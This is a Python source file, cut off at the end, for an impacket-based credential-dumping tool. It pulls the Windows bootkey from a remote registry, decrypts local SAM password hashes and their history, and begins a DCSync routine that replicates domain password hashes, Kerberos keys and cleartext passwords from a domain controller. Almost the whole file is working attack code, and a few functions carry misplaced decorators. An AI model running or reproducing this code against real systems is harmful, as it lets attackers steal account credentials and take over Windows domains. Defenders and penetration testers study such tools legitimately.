#!/usr/bin/env python3
import argparse
import getpass
import logging
import os
import random
import shutil
import string
import sys
import tempfile
import time
from binascii import hexlify, unhexlify
from datetime import datetime, timedelta
from struct import pack, unpack

from impacket import LOG, ntlm, system_errors
from impacket.ese import ESENT_DB
from impacket.crypto import transformKey
from impacket.dcerpc.v5 import drsuapi, epm, rrp, samr, scmr, transport
from impacket.dcerpc.v5.dtypes import NULL
from impacket.dcerpc.v5.rpcrt import (
    DCERPCException,
    RPC_C_AUTHN_GSS_NEGOTIATE,
    RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
)
from impacket.nt_errors import STATUS_MORE_ENTRIES
from impacket.smbconnection import SMBConnection, SessionError
from impacket.structure import Structure
from impacket.uuid import string_to_bin
from Cryptodome.Cipher import AES, ARC4, DES
from Cryptodome.Hash import MD5

__version__ = "1.0.0"

QWERTY = b"!@#$%^&*()qwertyUIOPAzxcvbnmQQQQQQQQQQQQ)(*@&%\0"
DIGITS = b"0123456789012345678901234567890123456789\0"
LMPASSWORD = b"LMPASSWORD\0"
NTPASSWORD = b"NTPASSWORD\0"

BOOTKEY_TRANSFORM = [8, 5, 4, 2, 11, 9, 13, 3, 0, 6, 1, 12, 14, 10, 15, 7]

EMPTY_LM_HASH = hexlify(ntlm.LMOWFv1("", "")).decode()
EMPTY_NT_HASH = hexlify(ntlm.NTOWFv1("", "")).decode()

ACB_DISABLED = 0x0001
ACB_PWNOTREQ = 0x0004
ACB_WSTRUST = 0x0080
ACB_AUTOLOCK = 0x0400

class SAM_KEY_DATA(Structure):
    structure = (
        ("Revision", "<L=0"),
        ("Length", "<L=0"),
        ("Salt", '16s=b""'),
        ("Key", '16s=b""'),
        ("CheckSum", '16s=b""'),
        ("Reserved", "<Q=0"),
    )

class SAM_HASH(Structure):
    structure = (
        ("PekID", "<H=0"),
        ("Revision", "<H=0"),
        ("Hash", '16s=b""'),
    )

class SAM_KEY_DATA_AES(Structure):
    structure = (
        ("Revision", "<L=0"),
        ("Length", "<L=0"),
        ("CheckSumLen", "<L=0"),
        ("DataLen", "<L=0"),
        ("Salt", '16s=b""'),
        ("Data", ":"),
    )

class SAM_HASH_AES(Structure):
    structure = (
        ("PekID", "<H=0"),
        ("Revision", "<H=0"),
        ("DataOffset", "<L=0"),
        ("Salt", '16s=b""'),
        ("Hash", ":"),
    )

class DOMAIN_ACCOUNT_F(Structure):
    structure = (
        ("Revision", "<L=0"),
        ("Unknown", "<L=0"),
        ("CreationTime", "<Q=0"),
        ("DomainModifiedCount", "<Q=0"),
        ("MaxPasswordAge", "<Q=0"),
        ("MinPasswordAge", "<Q=0"),
        ("ForceLogoff", "<Q=0"),
        ("LockoutDuration", "<q=0"),
        ("LockoutObservationWindow", "<Q=0"),
        ("ModifiedCountAtLastPromotion", "<Q=0"),
        ("NextRid", "<L=0"),
        ("PasswordProperties", "<L=0"),
        ("MinPasswordLength", "<H=0"),
        ("PasswordHistoryLength", "<H=0"),
        ("LockoutThreshold", "<H=0"),
        ("Unknown2", "<H=0"),
        ("ServerState", "<L=0"),
        ("ServerRole", "<H=0"),
        ("UasCompatibilityRequired", "<H=0"),
        ("Unknown3", "<Q=0"),
        ("Key0", ":"),
    )

class USER_ACCOUNT_V(Structure):
    structure = (
        ("Unknown", '12s=b""'),
        ("NameOffset", "<L=0"),
        ("NameLength", "<L=0"),
        ("Unknown2", "<L=0"),
        ("FullNameOffset", "<L=0"),
        ("FullNameLength", "<L=0"),
        ("Unknown3", "<L=0"),
        ("CommentOffset", "<L=0"),
        ("CommentLength", "<L=0"),
        ("Unknown4", "<L=0"),
        ("UserCommentOffset", "<L=0"),
        ("UserCommentLength", "<L=0"),
        ("Unknown5", "<L=0"),
        ("Unknown6", '12s=b""'),
        ("HomeDirOffset", "<L=0"),
        ("HomeDirLength", "<L=0"),
        ("Unknown7", "<L=0"),
        ("HomeDirConnectOffset", "<L=0"),
        ("HomeDirConnectLength", "<L=0"),
        ("Unknown8", "<L=0"),
        ("ScriptPathOffset", "<L=0"),
        ("ScriptPathLength", "<L=0"),
        ("Unknown9", "<L=0"),
        ("ProfilePathOffset", "<L=0"),
        ("ProfilePathLength", "<L=0"),
        ("Unknown10", "<L=0"),
        ("WorkstationsOffset", "<L=0"),
        ("WorkstationsLength", "<L=0"),
        ("Unknown11", "<L=0"),
        ("HoursAllowedOffset", "<L=0"),
        ("HoursAllowedLength", "<L=0"),
        ("Unknown12", "<L=0"),
        ("Unknown13", '12s=b""'),
        ("LMHashOffset", "<L=0"),
        ("LMHashLength", "<L=0"),
        ("Unknown14", "<L=0"),
        ("NTHashOffset", "<L=0"),
        ("NTHashLength", "<L=0"),
        ("Unknown15", "<L=0"),
        ("HistoryMeta", '24s=b""'),
        ("Data", ':=b""'),
    )

class USER_ACCOUNT_F(Structure):
    structure = (
        ("Unknown", '8s=b""'),
        ("LastLogonTimestamp", '8s=b""'),
        ("Unknown2", '8s=b""'),
        ("PasswordLastSetTimeStamp", '8s=b""'),
        ("AccountExpiresTimeStamp", '8s=b""'),
        ("LastIncorrectPasswordTimestamp", '8s=b""'),
        ("UserNumber", "<L=0"),
        ("Unknown3", "<L=0"),
        ("UserAccountControl", "<H=0"),
        ("Unknown4", "<H=0"),
        ("CountryCode", "<H=0"),
        ("Unknown5", "<H=0"),
        ("InvalidPWDCount", "<H=0"),
        ("NumberOfLogons", "<H=0"),
        ("Unknown6", "<L=0"),
        ("Unknown7", '8s=b""'),
    )

class Color:
    enabled = sys.stdout.isatty()

    @staticmethod
    def _wrap(code, text):
        if not Color.enabled:
            return text
        return "\033[%dm%s\033[0m" % (code, text)

    @staticmethod
    def red(text):
        return Color._wrap(31, text)

    @staticmethod
    def green(text):
        return Color._wrap(32, text)

    @staticmethod
    def yellow(text):
        return Color._wrap(33, text)

    @staticmethod
    def cyan(text):
        return Color._wrap(36, text)

    @staticmethod
    def dim(text):
        return Color._wrap(90, text)

def info(msg):
    print("[%s] %s" % (Color.cyan("*"), msg))

def good(msg):
    print("[%s] %s" % (Color.green("+"), msg))

def warn(msg):
    print("[%s] %s" % (Color.yellow("!"), msg))

def fail(msg):
    print("[%s] %s" % (Color.red("-"), msg))

def md5(data):
    return MD5.new(data).digest()

def des_keys_from_rid(rid):
    b = rid.to_bytes(4, "little")
    key1 = bytes(b[i] for i in (0, 1, 2, 3, 0, 1, 2))
    key2 = bytes(b[i] for i in (3, 0, 1, 2, 3, 0, 1))
    return transformKey(key1), transformKey(key2)

def transform_bootkey(scrambled):
    key = b""
    for i in range(len(scrambled)):
        key += scrambled[BOOTKEY_TRANSFORM[i] : BOOTKEY_TRANSFORM[i] + 1]
    return key

def classes_to_bootkey(class_names):
    """JD/Skew1/GBG/Data class-name hex strings -> descrambled bootkey."""
    raw = unhexlify("".join(class_names).encode("latin-1"))
    return transform_bootkey(raw)

def nt_time_to_datetime(nt_bytes):
    t = int.from_bytes(nt_bytes, "little")
    if t == 0:
        return None
    try:
        return datetime(1601, 1, 1) + timedelta(microseconds=t // 10)
    except (OverflowError, OSError, ValueError):
        return None

def binary_to_sid(data, without_prefix=False):
    if not data or len(data) < 12:
        return ""
    if without_prefix:
        return "S-1-5-21-%d-%d-%d" % unpack("<LLL", data[0:12])
    rev = data[0]
    auth = hexlify(data[2:8]).decode().lstrip("0")
    out = "S-%d-%s" % (rev, auth)
    for i in range(8, len(data) - (len(data) - 8) % 4, 4):
        out += "-%d" % unpack("<L", data[i : i + 4])[0]
    return out

def decrypt_aes_cbc(key, value, iv):
    plain = b""
    use_iv = iv != b"\x00" * 16
    cipher = AES.new(key, AES.MODE_CBC, iv)
    for index in range(0, len(value), 16):
        if not use_iv:
            cipher = AES.new(key, AES.MODE_CBC, iv)
        block = value[index : index + 16]
        if len(block) < 16:
            block += b"\x00" * (16 - len(block))
        plain += cipher.decrypt(block)
    return plain

class RegistryBackend(object):
    def get_value(self, key_path, value_name):
        raise NotImplementedError

    def enum_keys(self, key_path):
        raise NotImplementedError

    def get_bootkey(self):
        raise NotImplementedError

    def close(self):
        pass

class LiveRegistry(RegistryBackend):
    """Reads the target's live SYSTEM hive over DCE/RPC (MS-RRP).

    Used for the bootkey and policy values (the SYSTEM hive allows these
    reads over the network). NOTE: the SAM and SECURITY hives deny value
    reads to network registry clients (rpc_s_access_denied, even for
    admins), so SAM data always goes through hive save + local parsing.
    """

    SAM_ACCOUNT_PATHS = (
        "SAM\\SAM\\Domains\\Account",
        "SAM\\Domains\\Account",
    )

    def __init__(self, dce):
        self._dce = dce
        self._root = rrp.hOpenLocalMachine(dce)["phKey"]

    def _open_key(self, paths):
        if isinstance(paths, str):
            paths = (paths,)
        last_error = None
        for path in paths:
            try:
                return rrp.hBaseRegOpenKey(self._dce, self._root, path)["phkResult"]
            except rrp.DCERPCSessionError as e:
                last_error = e
        raise last_error

    def get_value(self, key_path, value_name):
        handle = self._open_key(key_path)
        try:
            _type, data = rrp.hBaseRegQueryValue(self._dce, handle, value_name)
        finally:
            rrp.hBaseRegCloseKey(self._dce, handle)
        return data

    def enum_keys(self, key_path):
        handle = self._open_key(key_path)
        names = []
        index = 0
        try:
            while True:
                try:
                    ans = rrp.hBaseRegEnumKey(self._dce, handle, index)
                except rrp.DCERPCSessionError as e:
                    if e.get_error_code() == system_errors.ERROR_NO_MORE_ITEMS:
                        break
                    raise
                names.append(ans["lpNameOut"].rstrip("\x00"))
                index += 1
        finally:
            rrp.hBaseRegCloseKey(self._dce, handle)
        return names

    def get_bootkey(self):
        try:
            current = self.get_value("SYSTEM\\Select", "Current")
            control_set = "ControlSet%03d" % current
        except Exception:
            control_set = "CurrentControlSet"
        lsa = "SYSTEM\\%s\\Control\\Lsa" % control_set
        parts = []
        for key in ("JD", "Skew1", "GBG", "Data"):
            handle = self._open_key("%s\\%s" % (lsa, key))
            try:
                ans = rrp.hBaseRegQueryInfoKey(self._dce, handle)
            finally:
                rrp.hBaseRegCloseKey(self._dce, handle)
            parts.append(ans["lpClassOut"].rstrip("\x00"))
        return classes_to_bootkey(parts)

class MiniHiveParser(object):
    """Minimal read-only registry-hive (regf) parser.

    Self-contained so remotehive works on any impacket release — older
    versions (pre-0.11) ship no usable parser in impacket.winregistry.
    Supports NK/VK/lf/lh/ri cells, class names and inline/cell value
    data. Key paths are hive-internal, '\\' separated, root = ''.
    """

    def __init__(self, hive):
        if hasattr(hive, "read") and hasattr(hive, "seek"):
            data = hive.read()
        else:
            with open(hive, "rb") as f:
                data = f.read()
        if data[:4] != b"regf":
            raise ValueError("not a registry hive file (missing regf header)")
        self._data = data
        root_off = unpack("<L", data[0x24:0x28])[0]
        nk = self._nk(root_off) if root_off > 0 else None
        if nk is None or nk["type"] != 0x2C:
            nk = self._scan_root()
        if nk is None:
            raise ValueError("root key not found in hive")
        self._root_off = nk["_offset"]

    def _cell(self, offset):
        """Payload of the allocated cell at hbin-relative offset."""
        start = 0x1000 + offset
        if offset < 0 or start + 4 > len(self._data):
            return b""
        size = unpack("<l", self._data[start : start + 4])[0]
        if size >= 0 or start + 4 - size > len(self._data):
            return b""
        return self._data[start + 4 : start + 4 - size - 4]

    def _scan_root(self):
        offset = 0x20
        limit = min(len(self._data) - 0x1000, 0x10000)
        while offset < limit:
            size = unpack("<l", self._data[0x1000 + offset : 0x1000 + offset + 4])[0]
            payload = self._cell(offset)
            if payload[:2] == b"nk" and unpack("<H", payload[2:4])[0] == 0x2C:
                nk = self._parse_nk(payload)
                nk["_offset"] = offset
                return nk
            offset += max(size if size > 0 else -size, 8)
        return None

    def _nk(self, offset):
        payload = self._cell(offset)
        if payload[:2] != b"nk":
            return None
        nk = self._parse_nk(payload)
        nk["_offset"] = offset
        return nk

    @staticmethod
    def _parse_nk(payload):
        name_len = unpack("<H", payload[0x48:0x4A])[0]
        return {
            "type": unpack("<H", payload[2:4])[0],
            "num_subkeys": unpack("<L", payload[0x14:0x18])[0],
            "subkey_list": unpack("<l", payload[0x1C:0x20])[0],
            "num_values": unpack("<L", payload[0x24:0x28])[0],
            "value_list": unpack("<l", payload[0x28:0x2C])[0],
            "class_offset": unpack("<l", payload[0x30:0x34])[0],
            "class_length": unpack("<H", payload[0x4A:0x4C])[0],
            "name": payload[0x4C : 0x4C + name_len],
        }

    def _lf_offsets(self, offset):
        """lf/lh list: entries are 8 bytes (4-byte NK offset + 4-byte hint)."""
        payload = self._cell(offset)
        if payload[:2] not in (b"lf", b"lh"):
            return []
        count = unpack("<H", payload[2:4])[0]
        return [unpack("<L", payload[4 + i * 8 : 8 + i * 8])[0] for i in range(count)]

    def _subkey_offsets(self, nk):
        if nk["num_subkeys"] == 0 or nk["subkey_list"] < 0:
            return []
        payload = self._cell(nk["subkey_list"])
        if payload[:2] == b"ri":
            count = unpack("<H", payload[2:4])[0]
            out = []
            for i in range(count):
                list_off = unpack("<L", payload[4 + i * 4 : 8 + i * 4])[0]
                out.extend(self._lf_offsets(list_off))
            return out
        return self._lf_offsets(nk["subkey_list"])

    def find_key(self, path):
        if path.startswith("\\"):
            path = path[1:]
        nk = self._nk(self._root_off)
        if path in ("", "\\"):
            return nk
        for component in path.split("\\"):
            found = None
            for sub_off in self._subkey_offsets(nk):
                sub = self._nk(sub_off)
                if sub is not None and sub["name"].decode("utf-8", errors="replace") == component:
                    found = sub
                    break
            if found is None:
                return None
            nk = found
        return nk

    def enum_keys(self, path):
        nk = self.find_key(path) if isinstance(path, str) else path
        if nk is None:
            return []
        out = []
        for sub_off in self._subkey_offsets(nk):
            sub = self._nk(sub_off)
            if sub is not None:
                out.append(sub["name"].decode("utf-8", errors="replace"))
        return out

    def get_value(self, key_path, value_name, default=None):
        nk = self.find_key(key_path) if isinstance(key_path, str) else key_path
        if nk is None or nk["num_values"] == 0 or nk["value_list"] < 0:
            return default
        base = 0x1000 + nk["value_list"] + 4
        for i in range(nk["num_values"]):
            vk_off = unpack("<L", self._data[base + i * 4 : base + i * 4 + 4])[0]
            if vk_off <= 0:
                continue
            payload = self._cell(vk_off)
            if payload[:2] != b"vk":
                continue
            name_len = unpack("<H", payload[2:4])[0]
            data_len = unpack("<l", payload[4:8])[0]
            data_off = unpack("<L", payload[8:12])[0]
            vtype = unpack("<L", payload[12:16])[0]
            name = payload[0x14 : 0x14 + name_len] if name_len else b""
            if name != (value_name.encode() if value_name else b""):
                continue
            if data_len == 0:
                return (vtype, b"")
            if data_len < 0:
                return (vtype, pack("<L", data_off)[: -data_len])
            return (vtype, self._cell_data(data_off, data_len))
        return default

    def _cell_data(self, offset, length):
        start = 0x1000 + offset + 4
        return self._data[start : start + length]

    def get_class(self, path):
        nk = self.find_key(path) if isinstance(path, str) else path
        if nk is None or nk["class_offset"] < 0:
            return None
        cls = self._cell(nk["class_offset"])
        return cls[: nk["class_length"]] if nk["class_length"] else cls

class HiveFileRegistry(RegistryBackend):
    """Parses a downloaded/offline hive file (self-contained regf parser).

    Key paths are hive-internal (e.g. 'SAM\\Domains\\Account' inside the SAM
    hive file, '\\Select' inside the SYSTEM hive file).
    """

    def __init__(self, hive_path):
        self._parser = MiniHiveParser(hive_path)

    def get_value(self, key_path, value_name):
        res = self._parser.get_value(key_path, value_name)
        if res is None:
            raise KeyError("%s\\%s not found in hive" % (key_path, value_name))
        return res[1]

    def enum_keys(self, key_path):
        return self._parser.enum_keys(key_path)

    def get_bootkey(self):
        current = self.get_value("\\Select", "Current")
        if isinstance(current, bytes):
            current = int.from_bytes(current, "little")
        control_set = "ControlSet%03d" % current
        parts = []
        for key in ("JD", "Skew1", "GBG", "Data"):
            cls = self._parser.get_class("\\%s\\Control\\Lsa\\%s" % (control_set, key))
            if not cls:
                raise KeyError("missing class name for %s" % key)
            if b"\x00" in cls[:16]:
                digit = cls[:16].decode("utf-16le", errors="ignore")
            else:
                digit = cls.decode("latin-1")
            parts.append(digit.rstrip("\x00"))
        return classes_to_bootkey(parts)

    def close(self):
        pass

class DictRegistry(RegistryBackend):
    """In-memory registry used by the unit tests."""

    def __init__(self, keys=None, values=None, bootkey=None):
        self.keys = keys or {}
        self.values = values or {}
        self._bootkey = bootkey

    def get_value(self, key_path, value_name):
        return self.values[key_path][value_name]

    def enum_keys(self, key_path):
        return list(self.keys.get(key_path, []))

    def get_bootkey(self):
        return self._bootkey

class SAMUser(object):
    def __init__(self):
        self.name = ""
        self.rid = 0
        self.lm_hash = b""
        self.nt_hash = b""
        self.enabled = True
        self.locked = False
        self.pwd_not_required = False
        self.machine_account = False
        self.pwd_last_set = None
        self.comment = ""
        self.full_name = ""
        self.history = {"nt": [], "lm": []}

    @property
    def lm_hex(self):
        return hexlify(self.lm_hash).decode() if self.lm_hash else EMPTY_LM_HASH

    @property
    def nt_hex(self):
        return hexlify(self.nt_hash).decode() if self.nt_hash else EMPTY_NT_HASH

    @property
    def has_hashes(self):
        return bool(self.nt_hash or self.lm_hash)

    @property
    def blank_password(self):
        return not self.nt_hash or self.nt_hex == EMPTY_NT_HASH

    def pwdump_line(self):
        return "%s:%d:%s:%s:::" % (self.name, self.rid, self.lm_hex, self.nt_hex)

class SAMDumper(object):
    ACCOUNT = "SAM\\Domains\\Account"

    def __init__(self, backend, bootkey, include_all=False, with_history=False):
        self.backend = backend
        self.bootkey = bootkey
        self.include_all = include_all
        self.with_history = with_history
        self.hbootkey = None
        self.computer_sid = None
        self._account_path = self._resolve_account_path()

    def _resolve_account_path(self):
        if isinstance(self.backend, LiveRegistry):
            candidates = list(self.backend.SAM_ACCOUNT_PATHS)
        else:
            candidates = [self.ACCOUNT]
        for candidate in candidates:
            try:
                self.backend.get_value(candidate, "F")
                return candidate
            except Exception:
                continue
        raise RuntimeError(
            "Could not locate SAM\\Domains\\Account in the registry backend "
            "(F value unreadable) — the hive data looks invalid or truncated."
        )

    def _get_hbootkey(self, f_value):
        domain = DOMAIN_ACCOUNT_F(f_value)
        revision = domain["Key0"][0:1]
        if revision == b"\x01":
            kd = SAM_KEY_DATA(domain["Key0"])
            rc4_key = md5(kd["Salt"] + QWERTY + self.bootkey + DIGITS)
            hbootkey = ARC4.new(rc4_key).encrypt(kd["Key"] + kd["CheckSum"])
            checksum = md5(hbootkey[:16] + DIGITS + hbootkey[:16] + QWERTY)
            if checksum != hbootkey[16:]:
                raise RuntimeError(
                    "HashedBootKey checksum failed — a syskey/startup key is "
                    "probably configured on this target."
                )
            return hbootkey
        if revision == b"\x02":
            kd = SAM_KEY_DATA_AES(domain["Key0"])
            data = kd["Data"][: kd["DataLen"]]
            return decrypt_aes_cbc(self.bootkey, data, kd["Salt"])
        raise RuntimeError("unknown SAM key data revision %r" % revision)

    def _decrypt_hash(self, rid, encrypted, constant, new_style):
        if not new_style:
            rc4_key = md5(self.hbootkey[:16] + rid.to_bytes(4, "little") + constant)
            key = ARC4.new(rc4_key).encrypt(encrypted["Hash"])
        else:
            key = decrypt_aes_cbc(self.hbootkey[:16], encrypted["Hash"], encrypted["Salt"])[:16]
        k1, k2 = des_keys_from_rid(rid)
        return DES.new(k1, DES.MODE_ECB).decrypt(key[:8]) + DES.new(k2, DES.MODE_ECB).decrypt(key[8:])

    def _unwrap_history_block(self, rid, block16):
        k1, k2 = des_keys_from_rid(rid)
        return DES.new(k1, DES.MODE_ECB).decrypt(block16[:8]) + DES.new(k2, DES.MODE_ECB).decrypt(block16[8:16])

    def _decrypt_history_entries_aes(self, rid, entries):
        out = []
        key = self.hbootkey[:16]
        for salt, enc in entries:
            if not enc or len(enc) % 16 or not salt or len(salt) != 16:
                continue
            plain = AES.new(key, AES.MODE_CBC, iv=salt).decrypt(enc)
            for off in range(0, len(plain), 16):
                block = plain[off : off + 16]
                if len(block) < 16:
                    break
                out.append(self._unwrap_history_block(rid, block))
        return out

    def _scan_v_for_aes_entries(self, vdata):
        entries = []
        length = len(vdata)
        offset = 0x100 if length > 0x200 else 0
        while offset + 20 <= length:
            salt = vdata[offset : offset + 16]
            data_len = int.from_bytes(vdata[offset + 16 : offset + 20], "little")
            if data_len == 0 or data_len > 0x2000:
                offset += 4
                continue
            data_off = offset + 20
            if data_off + data_len > length or data_len % 16:
                offset += 4
                continue
            entries.append((salt, vdata[data_off : data_off + data_len]))
            offset = data_off + data_len
            if offset % 4:
                offset += 4 - (offset % 4)
        return entries

    def _extract_history(self, rid, new_style, user_account):
        """Returns {'nt': [hash...], 'lm': [hash...]} of old passwords.

        Windows stores the NT history in the first slot and the LM history
        in the second (see impacket secretsdump); we keep them separated.
        """
        result = {"nt": [], "lm": []}
        if not new_style or not self.with_history:
            return result
        meta = user_account["HistoryMeta"]
        data = user_account["Data"]
        slots = (
            ("nt", int.from_bytes(meta[12:16], "little"), int.from_bytes(meta[16:20], "little")),
            ("lm", int.from_bytes(meta[0:4], "little"), int.from_bytes(meta[4:8], "little")),
        )
        for name, offset, length in slots:
            if offset <= 0 or length <= 0 or offset + length > len(data):
                continue
            blob = data[offset : offset + length]
            entries = []
            if length >= 24:
                try:
                    record = SAM_HASH_AES(blob)
                    enc = record["Hash"]
                    if enc:
                        enc = enc[: len(enc) - (len(enc) % 16)]
                        if enc:
                            entries = self._decrypt_history_entries_aes(rid, [(record["Salt"], enc)])
                except Exception:
                    entries = []
            if not entries:
                entries = self._decrypt_history_entries_aes(rid, self._scan_v_for_aes_entries(blob))
            result[name].extend(entries)
        return result

    def dump(self):
        f_value = self.backend.get_value(self._account_path, "F")
        self.hbootkey = self._get_hbootkey(f_value)

        try:
            v_domain = self.backend.get_value(self._account_path, "V")
            self.computer_sid = binary_to_sid(v_domain[-12:], without_prefix=True)
        except Exception:
            self.computer_sid = None

        users = []
        for rid_key in self.backend.enum_keys(self._account_path + "\\Users"):
            if rid_key == "Names":
                continue
            try:
                rid = int(rid_key, 16)
            except ValueError:
                continue

            user_path = "%s\\Users\\%s" % (self._account_path, rid_key)
            user = SAMUser()
            user.rid = rid
            try:
                uf = USER_ACCOUNT_F(self.backend.get_value(user_path, "F"))
                flags = uf["UserAccountControl"]
                user.enabled = not bool(flags & ACB_DISABLED)
                user.locked = bool(flags & ACB_AUTOLOCK)
                user.pwd_not_required = bool(flags & ACB_PWNOTREQ)
                user.machine_account = bool(flags & ACB_WSTRUST)
                user.pwd_last_set = nt_time_to_datetime(uf["PasswordLastSetTimeStamp"])
            except Exception as e:
                LOG.debug("F value parse failed for RID %d: %s", rid, e)

            raw_v = self.backend.get_value(user_path, "V")
            ua = USER_ACCOUNT_V(raw_v)
            data = ua["Data"]

            def field(off_attr, len_attr):
                off, ln = ua[off_attr], ua[len_attr]
                if not ln or off + ln > len(data):
                    return ""
                try:
                    return data[off : off + ln].decode("utf-16le").rstrip("\x00")
                except Exception:
                    return ""

            user.name = field("NameOffset", "NameLength")
            user.comment = field("CommentOffset", "CommentLength")
            user.full_name = field("FullNameOffset", "FullNameLength")

            if ua["NTHashLength"] == 0 and ua["LMHashLength"] == 0:
                if self.include_all:
                    user.history = self._extract_history(rid, False, ua)
                    users.append(user)
                continue

            new_style = data[ua["NTHashOffset"] :][2:3] != b"\x01" if ua["NTHashLength"] else False

            enc_lm = enc_nt = None
            if new_style:
                if ua["LMHashLength"] == 24:
                    enc_lm = SAM_HASH_AES(data[ua["LMHashOffset"] : ua["LMHashOffset"] + 24])
                if ua["NTHashLength"] >= 24:
                    enc_nt = SAM_HASH_AES(data[ua["NTHashOffset"] : ua["NTHashOffset"] + ua["NTHashLength"]])
            else:
                if ua["LMHashLength"] == 20:
                    enc_lm = SAM_HASH(data[ua["LMHashOffset"] : ua["LMHashOffset"] + 20])
                if ua["NTHashLength"] == 20:
                    enc_nt = SAM_HASH(data[ua["NTHashOffset"] : ua["NTHashOffset"] + 20])

            if enc_lm:
                user.lm_hash = self._decrypt_hash(rid, enc_lm, LMPASSWORD, new_style)
            if enc_nt:
                user.nt_hash = self._decrypt_hash(rid, enc_nt, NTPASSWORD, new_style)

            user.history = self._extract_history(rid, new_style, ua)
            users.append(user)
        return users

KERBEROS_TYPE = {
    1: "dec-cbc-crc",
    3: "des-cbc-md5",
    17: "aes128-cts-hmac-sha1-96",
    18: "aes256-cts-hmac-sha1-96",
    0xFFFFFF74: "rc4_hmac",
}

@staticmethod
def parse_user_properties(data):
    """-> [(PropertyName, PropertyValue-hex)] or [].

    Two layouts are seen in the wild: the documented one
    (Reserved1/Length/Reserved2/PropertyCount header, 12 bytes) and a
    newer variant with a 0x50 property signature at offset 108.
    """
    candidates = []
    if len(data) >= 12:
        candidates.append((2, 12, unpack("<H", data[10:12])[0]))
    if len(data) >= 112 and unpack("<H", data[108:110])[0] == 0x50:
        candidates.insert(0, (2, 112, unpack("<H", data[110:112])[0]))
    for _, start, count in candidates:
        if not 0 < count <= 64:
            continue
        props = []
        pos = start
        ok = True
        for _ in range(count):
            if pos + 6 > len(data):
                ok = False
                break
            name_len, value_len = unpack("<HH", data[pos : pos + 4])
            if name_len > 512 or value_len > 8192:
                ok = False
                break
            pos += 6
            name = data[pos : pos + name_len]
            pos += name_len
            value = data[pos : pos + value_len]
            pos += value_len
            if len(name) != name_len or len(value) != value_len:
                ok = False
                break
            props.append((name.decode("utf-16le", errors="replace"),
                          value.decode("latin-1")))
        if ok and props:
            return props
    return []

@staticmethod
def parse_kerb_newer_keys(value):
    """KERB_STORED_CREDENTIAL_NEW -> [(keytype, key bytes)]"""
    if len(value) < 26:
        return []
    count = unpack("<H", value[4:6])[0]
    if count > 64:
        return []
    out = []
    pos = 24
    for _ in range(count):
        if pos + 24 > len(value):
            break
        key_type = unpack("<L", value[pos + 12 : pos + 16])[0]
        key_length = unpack("<L", value[pos + 16 : pos + 20])[0]
        key_offset = unpack("<L", value[pos + 20 : pos + 24])[0]
        pos += 24
        key = value[key_offset : key_offset + key_length]
        if len(key) == key_length:
            out.append((key_type, key))
    return out

def parse_supp_creds(blob):
    """-> (kerberos_keys, cleartext) from decrypted supplementalCredentials."""
    keys, cleartext = [], ""
    for prop_name, prop_value in parse_user_properties(blob):
        if prop_name == "Primary:Kerberos-Newer-Keys":
            for key_type, key_value in parse_kerb_newer_keys(unhexlify(prop_value)):
                key_name = KERBEROS_TYPE.get(key_type, hex(key_type))
                keys.append((key_name, hexlify(key_value).decode()))
        elif prop_name == "Primary:CLEARTEXT":
            try:
                cleartext = unhexlify(prop_value).decode("utf-16le")
            except UnicodeDecodeError:
                cleartext = "0x%s" % prop_value
    return keys, cleartext

class DomainAccount(object):
    def __init__(self):
        self.name = ""
        self.domain = ""
        self.rid = 0
        self.lm_hash = b""
        self.nt_hash = b""
        self.enabled = True
        self.pwd_last_set = None
        self.kerberos_keys = []
        self.cleartext = ""

    @property
    def lm_hex(self):
        return hexlify(self.lm_hash).decode() if self.lm_hash else EMPTY_LM_HASH

    @property
    def nt_hex(self):
        return hexlify(self.nt_hash).decode() if self.nt_hash else EMPTY_NT_HASH

    @property
    def full_name(self):
        return "%s\\%s" % (self.domain, self.name) if self.domain else self.name

    def pwdump_line(self):
        return "%s:%d:%s:%s:::" % (self.full_name, self.rid, self.lm_hex, self.nt_hex)

class DCSyncDumper(object):
    ATTRTYP_TO_ATTID = {
        "userPrincipalName": "1.2.840.113556.1.4.656",
        "sAMAccountName": "1.2.840.113556.1.4.221",
        "unicodePwd": "1.2.840.113556.1.4.90",
        "dBCSPwd": "1.2.840.113556.1.4.55",
        "supplementalCredentials": "1.2.840.113556.1.4.125",
        "objectSid": "1.2.840.113556.1.4.146",
        "pwdLastSet": "1.2.840.113556.1.4.96",
        "userAccountControl": "1.2.840.113556.1.4.8",
    }
    NAME_TO_ATTRTYP = {
        "userPrincipalName": 0x90290,
        "sAMAccountName": 0x900DD,
        "unicodePwd": 0x9005A,
        "dBCSPwd": 0x90037,
        "supplementalCredentials": 0x9007D,
        "objectSid": 0x90092,
        "pwdLastSet": 0x90060,
        "userAccountControl": 0x90008,
    }
    def __init__(self, session, domain=None):
        self.session = session
        self.domain = domain
        self._dce = None
        self._h_drs = None
        self._dsa_guid = None
        self._prefix_table = []
        self._partial_attr_set = None
        self._samr = None
        self._domain_handle = None
        self.domain_sid = None

    def _connect_drs(self):
        binding = epm.hept_map(self.session.target, drsuapi.MSRPC_UUID_DRSUAPI, protocol="ncacn_ip_tcp")
        rpc = transport.DCERPCTransportFactory(binding)
        rpc.setRemoteHost(self.session.target)
        rpc.setRemoteName(self.session.target)
        if hasattr(rpc, "set_credentials"):
            rpc.set_credentials(*self.session.smb.getCredentials())
            rpc.set_kerberos(self.session.kerberos, self.session.dc_ip)
        dce = rpc.get_dce_rpc()
        dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
        if self.session.kerberos:
            dce.set_auth_type(RPC_C_AUTHN_GSS_NEGOTIATE)
        dce.connect()
        dce.bind(drsuapi.MSRPC_UUID_DRSUAPI)

        request = drsuapi.DRSBind()
        request["puuidClientDsa"] = drsuapi.NTDSAPI_CLIENT_GUID
        drs = drsuapi.DRS_EXTENSIONS_INT()
        drs["cb"] = len(drs)
        drs["dwFlags"] = (drsuapi.DRS_EXT_GETCHGREQ_V6 | drsuapi.DRS_EXT_GETCHGREPLY_V6 |
                          drsuapi.DRS_EXT_GETCHGREQ_V8 | drsuapi.DRS_EXT_STRONG_ENCRYPTION |
                          drsuapi.DRS_EXT_NONDOMAIN_NCS)
        drs["SiteObjGuid"] = drsuapi.NULLGUID
        drs["Pid"] = 0
        drs["dwReplEpoch"] = 0
        drs["dwFlagsExt"] = 0
        drs["ConfigObjGUID"] = drsuapi.NULLGUID
        drs["dwExtCaps"] = 0xFFFFFFFF
        request["pextClient"]["cb"] = len(drs)
        request["pextClient"]["rgb"] = list(drs.getData())
        resp = dce.request(request)
        self._h_drs = resp["phDrs"]

        answer = drsuapi.DRS_EXTENSIONS_INT()
        raw = b"".join(resp["ppextServer"]["rgb"]) + b"\x00" * (
